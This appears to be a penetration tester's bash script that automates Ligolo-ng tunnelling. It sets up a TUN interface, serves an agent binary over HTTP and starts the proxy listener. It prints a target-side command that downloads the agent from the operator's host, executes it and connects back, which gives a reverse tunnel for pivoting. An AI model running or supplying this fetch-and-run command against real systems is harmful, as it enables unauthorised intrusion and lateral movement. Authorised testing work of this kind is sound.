#!/bin/bash

# Ligolo-ng Automation Script
# Based on local guide

USER="kali"
INTERFACE="ligolo"

echo "[*] Setting up Ligolo-ng interface..."

# 1. Check if interface exists, if not create it
if ! ip link show $INTERFACE > /dev/null 2>&1; then
    echo "    -> Creating '$INTERFACE' interface for user '$USER'..."
    sudo ip tuntap add user $USER mode tun $INTERFACE
    sudo ip link set $INTERFACE up
    echo "    -> Interface created and set to UP."
else
    echo "    -> Interface '$INTERFACE' already exists."
fi

# 2. Display current status
echo ""
echo "[*] Interface Config:"
ip addr show $INTERFACE

echo ""
echo "[*] Ready to start proxy and file server."
echo ""

# Get local IP (try to guess the likely interface, usually tun0 or eth0)
LOCAL_IP=$(hostname -I | awk '{print $1}')

# PROMPT 1: Start HTTP Server (Background)
echo "[*] STEP 1: HOST AGENT"
if [ -f "./agent" ]; then
    read -p "Do you want to start a Python HTTP server (port 8001) in the background? (y/n): " -n 1 -r
    echo ""
    if [[ $REPLY =~ ^[Yy]$ ]]; then
        echo "    -> Starting HTTP server..."
        python3 -m http.server 8001 > /dev/null 2>&1 &
        HTTP_PID=$!
        echo "    -> Server running (PID: $HTTP_PID)."
        
        echo ""
        echo "    [+] COMMAND TO RUN ON TARGET:"
        echo "        wget http://$LOCAL_IP:8001/agent -O /tmp/agent && chmod +x /tmp/agent && /tmp/agent -connect $LOCAL_IP:11601 -ignore-cert"
        echo ""
    fi
else
    echo "[!] 'agent' binary not found. Skipping file server."
fi

# PROMPT 2: Start Proxy (Foreground)
echo "[*] STEP 2: START LISTENER"
read -p "Do you want to start the ligolo proxy now? (y/n): " -n 1 -r
echo ""
if [[ $REPLY =~ ^[Yy]$ ]]; then
    if [ -f "./proxy" ]; then
        echo "    -> Starting proxy..."
        echo "    [!] When done, type 'exit' in the proxy to stop it."
        ./proxy -selfcert
    else
        echo "[!] ./proxy binary not found."
    fi
fi

# Cleanup
if [ ! -z "$HTTP_PID" ]; then
    echo ""
    echo "[*] Stopping background HTTP server (PID: $HTTP_PID)..."
    kill $HTTP_PID
fi
